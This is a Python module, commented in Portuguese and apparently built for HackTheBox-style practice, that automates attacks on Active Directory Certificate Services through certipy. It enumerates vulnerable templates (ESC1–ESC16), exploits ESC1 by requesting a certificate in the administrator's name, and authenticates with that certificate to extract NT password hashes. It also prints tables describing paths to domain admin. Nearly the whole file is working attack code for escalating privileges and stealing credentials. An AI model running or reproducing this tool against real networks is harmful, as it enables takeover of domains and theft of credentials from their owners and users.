"""
ADCS (Active Directory Certificate Services) attack module.
Cobre: certipy enumerate, ESC1 (SAN abuse), ESC8 (NTLM relay to ADCS).
Referência: fries.htb, hercules.htb, signed.htb writeups.
"""
import json
import subprocess
import re
from pathlib import Path
from rich.console import Console
from rich.table import Table

console = Console()


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


def enumerate_adcs(domain: str, dc: str, user: str, password: str | None,
                   ntlm_hash: str | None, loot_dir: Path,
                   dry_run: bool = False) -> dict:
    """
    certipy find — enumera templates, CAs e vulnerabilidades ESC.
    Retorna dict com vulnerabilidades encontradas por categoria.
    """
    console.print("\n[cyan][*] ADCS — enumerando templates com certipy[/cyan]")
    out = loot_dir / "adcs"
    out.mkdir(parents=True, exist_ok=True)

    cmd = ["certipy", "find", "-u", f"{user}@{domain}", "-dc-ip", dc,
           "-output", str(out / "certipy"), "-json"]
    if password:
        cmd += ["-p", password]
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]

    rc, stdout, stderr = _run(cmd, dry_run)

    vulns: dict[str, list] = {
        "ESC1": [], "ESC2": [], "ESC3": [], "ESC4": [],
        "ESC6": [], "ESC8": [], "ESC16": [],
    }

    json_file = out / "certipy_Certipy.json"
    if not dry_run and json_file.exists():
        vulns = _parse_certipy_json(json_file)
    elif not dry_run:
        # fallback: grep stderr/stdout
        vulns = _parse_certipy_text(stdout + stderr)

    _print_adcs_summary(vulns)
    return vulns


def exploit_esc1(domain: str, dc: str, user: str, password: str | None,
                 ntlm_hash: str | None, template: str, ca: str,
                 upn: str, loot_dir: Path,
                 dry_run: bool = False) -> Path | None:
    """
    ESC1: template com ENROLLEE_SUPPLIES_SUBJECT + ClientAuthentication EKU.
    Solicita certificado com SAN = UPN do alvo (ex: administrator@domain).
    """
    console.print(f"\n[red][*] ADCS ESC1 — solicitando cert como '{upn}'[/red]")
    out_pfx = loot_dir / "adcs" / "esc1_admin"

    cmd = ["certipy", "req", "-u", f"{user}@{domain}", "-dc-ip", dc,
           "-ca", ca, "-template", template,
           "-upn", upn, "-out", str(out_pfx)]
    if password:
        cmd += ["-p", password]
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]

    rc, _, _ = _run(cmd, dry_run)
    pfx = Path(str(out_pfx) + ".pfx")

    if dry_run:
        console.print(f"[dim][dry-run] PFX → {pfx}[/dim]")
        return pfx
    if pfx.exists():
        console.print(f"[green][+] PFX ESC1 → {pfx}[/green]")
        return pfx
    console.print("[red][-] ESC1: falha ao obter certificado.[/red]")
    return None


def cert_auth(domain: str, dc: str, pfx: Path,
              loot_dir: Path, dry_run: bool = False) -> dict[str, str]:
    """
    certipy auth — autentica com certificado PFX e extrai NT hash.
    Retorna {"user": ..., "nt_hash": ...}.
    """
    console.print(f"\n[cyan][*] certipy auth — autenticando com {pfx.name}[/cyan]")
    cmd = ["certipy", "auth", "-pfx", str(pfx), "-dc-ip", dc]
    rc, stdout, _ = _run(cmd, dry_run)

    result = {}
    if dry_run:
        result = {"user": "Administrator", "nt_hash": "<dry-run-hash>"}
        return result

    nt = re.search(r"Got hash for [^:]+:\s*([0-9a-f]{32})", stdout, re.IGNORECASE)
    usr = re.search(r"Got hash for (.+?):", stdout, re.IGNORECASE)
    if nt:
        result["nt_hash"] = nt.group(1)
        result["user"] = usr.group(1).strip() if usr else "unknown"
        console.print(f"[green][+] NT hash via cert: {result['user']} → {result['nt_hash']}[/green]")
    else:
        console.print("[yellow][!] certipy auth: hash não extraído — verificar output acima.[/yellow]")
    return result


def _parse_certipy_json(json_file: Path) -> dict[str, list]:
    vulns: dict[str, list] = {k: [] for k in ("ESC1","ESC2","ESC3","ESC4","ESC6","ESC8","ESC16")}
    try:
        data = json.loads(json_file.read_text())
        for template in data.get("Certificate Templates", {}).values():
            for esc in vulns:
                if template.get(esc):
                    vulns[esc].append(template.get("Template Name", "?"))
        for ca in data.get("Certificate Authorities", {}).values():
            if ca.get("ESC8"):
                vulns["ESC8"].append(ca.get("CA Name", "?"))
    except Exception as e:
        console.print(f"[yellow][!] Erro ao parsear certipy JSON: {e}[/yellow]")
    return vulns


def _parse_certipy_text(text: str) -> dict[str, list]:
    vulns: dict[str, list] = {k: [] for k in ("ESC1","ESC2","ESC3","ESC4","ESC6","ESC8","ESC16")}
    for esc in vulns:
        matches = re.findall(rf"{esc}[^a-z0-9]", text, re.IGNORECASE)
        if matches:
            vulns[esc].append("(detectado no output)")
    return vulns


def _print_adcs_summary(vulns: dict[str, list]) -> None:
    found = {k: v for k, v in vulns.items() if v}
    if not found:
        console.print("[dim]    Nenhuma vulnerabilidade ADCS encontrada.[/dim]")
        return
    tbl = Table(title="ADCS — Vulnerabilidades", show_header=True)
    tbl.add_column("ESC", style="red bold")
    tbl.add_column("Templates/CAs afetados")
    tbl.add_column("Impacto")
    impact = {
        "ESC1": "Certificado com qualquer UPN → auth como DA",
        "ESC2": "Template genérico → escalar para ESC1",
        "ESC3": "Enrollment Agent → impersonar qualquer usuário",
        "ESC4": "Template write access → modificar para ESC1",
        "ESC6": "EDITF_ATTRIBUTESUBJECTALTNAME2 na CA → SAN em qualquer template",
        "ESC8": "Relay NTLM para ADCS HTTP → cert de DA",
        "ESC16": "Template com szOID_NTDS_CA_SECURITY_EXT ausente",
    }
    for esc, items in found.items():
        tbl.add_row(esc, ", ".join(items), impact.get(esc, ""))
    console.print(tbl)
    console.print(f"[bold red][!] ADCS vulnerável — caminho rápido para DA disponível.[/bold red]")


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        return (parts[0] or "aad3b435b51404eeaad3b435b51404ee"), parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
